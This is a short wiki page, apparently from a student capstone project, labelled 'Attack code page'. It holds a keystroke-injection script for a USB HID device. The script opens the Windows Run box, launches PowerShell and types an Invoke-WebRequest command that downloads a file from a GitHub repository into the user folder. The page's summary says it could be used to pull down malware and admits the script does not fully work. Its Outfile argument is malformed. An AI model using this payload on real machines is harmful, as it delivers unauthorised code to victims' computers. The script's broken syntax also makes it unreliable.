# Attack code page
<details>

<summary>Opening powerhshell and getting a web request</summary>

Created 12/3/25. 

**Summary**: Works by opening powershell and then getting a web request. Doesn't fully work due to needing premissions for the request, could be used to pull down malware or other services from our wiki.
```
REM Example Modifier Key Combo Keystroke Injection for Windows
ATTACKMODE HID STORAGE
DELAY 250
WINDOWS-r
DELAY 500
STRING powershell.exe
DELAY 500
ENTER
DELAY 500
STRING 
DELAY 1000
STRING Invoke-WebRequest -Uri https://github.com/GavinFrancisco/Capstone-Wiki---CCC-410/blob/main/testing -Outfile = C:\Users\
DELAY 500
ENTER
```

</details>
